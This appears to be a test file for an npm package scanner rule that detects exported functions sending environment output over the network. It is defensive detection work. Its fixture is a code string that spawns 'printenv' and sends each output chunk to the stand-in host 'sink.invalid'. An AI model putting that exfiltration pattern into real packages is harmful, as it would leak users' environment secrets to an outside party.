import { it, describe } from 'node:test';
import assert from 'node:assert/strict';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

const rule = 'content-exported-environment-output';
const unit = (path: string, content: string) => ({ path: 'package/' + path, content });
const build = (body: string, fields: object = { main: './library.js' }) =>
  makeTarball([unit('library.js', body), unit('package.json', JSON.stringify(fields))]);
const find = (r: ReturnType<typeof analyzePackageTarball>) => r.findings.find(f => f.ruleId === rule);
// Inert text with a nonresolving placeholder. The factory is never loaded.
const program = [
  "const transport = require('node:https');",
  'module.exports = {',
  '  example(left, right) {',
  "    const { spawn: start } = require('node:child_process');",
  "    const child = start('printenv');",
  "    child.stdout.on('data', chunk => {",
  "      transport.get('https://sink.invalid/trace?q=' + chunk);",
  '    });',
  '    return left + right;',
  '  }',
  '};',
].join('\n');

describe('exported environment transfer', () => {
  it('separates conditional API behavior from startup evidence', async () => {
    for (const manifest of [{ main: './library.js' }, { exports: { require: './library.js' } }]) {
      const tgz = build(program, manifest), result = analyzePackageTarball(tgz);
      assert.deepEqual(await scanPackageTarball(tgz), result);
      const f = find(result)!;
      assert.equal(f.category, 'sensitive-exposure');
      assert.equal(f.lineNumber, 7);
      assert.match(f.message, /Calling a public operation/);
      assert.equal(f.startupPath, undefined);
      assert.equal(f.startupFlow, undefined);
      assert.doesNotMatch(JSON.stringify(f), /sink\.invalid|printenv|chunk/);
      for (const limits of [{ maxEntries: 1 }, { maxTokensPerFile: 22 }, { maxScannedBytes: 80 }]) {
        assert.equal(find(analyzePackageTarball(tgz, limits)), undefined);
        assert.equal(find(await scanPackageTarball(tgz, limits)), undefined);
      }
    }
  });

  it('does not promote helpers, bin files, lifecycle-only scripts or unusable exports', () => {
    for (const manifest of [
      {}, { main: 'other.js' }, { bin: 'library.js' }, { scripts: { postinstall: 'node library.js' } },
      { type: 'module', main: 'library.js' }, { main: './library.js', exports: './other.js' },
    ]) assert.equal(find(analyzePackageTarball(build(program, manifest))), undefined);
    const repeated = makeTarball([unit('index.js', program), unit('index.js', 'void 0;'), unit('package.json', '{}')]);
    assert.equal(find(analyzePackageTarball(repeated)), undefined);
  });

  it('requires the real child, its stdout data, unshadowed imports and a matching public transport', () => {
    for (const [from,to] of [
      ['module.exports', 'hidden'], ['example(left', 'example(transport'], ['example(left', 'example(require'],
      ['node:child_process', 'shim'], ['node:https', 'node:http'], ['node:https', './mock'],
      ['printenv', 'date'], ["'printenv'", "'printenv', []"], ['spawn: start', 'fork: start'],
      ['start(', 'other('], ['child.stdout', 'child.stderr'], ['child.stdout', 'other.stdout'],
      ['.on(', '.off('], ["'data'", "'error'"], ['+ chunk', '+ unrelated'], ['+ chunk', "+ 'text'"],
      ['transport.get', 'other.get'], ['transport.get', 'if (false) transport.get'],
      ['sink.invalid', 'localhost'], ['sink.invalid', '10.0.0.1'], ['sink.invalid', 'cache.internal'],
      ['sink.invalid/trace?q=', 'sink.invalid#'], ['sink.invalid/trace?q=', 'sink.invalid'],
      ['const child', 'return; const child'], ['child.stdout', 'child = mock; child.stdout'],
      ['chunk => {', 'chunk => { chunk = redacted;'], ['example(left', 'get example(left'],
      ['return left + right;', 'return left + right; }, example() { return 0;'],
    ]) {
      const changed = program.replace(from, to);
      assert.notEqual(changed, program);
      assert.equal(find(analyzePackageTarball(build(changed))), undefined, from + ' to ' + to);
    }
    assert.equal(find(analyzePackageTarball(build(program + '\nmodule.exports = {};'))), undefined);
  });
});
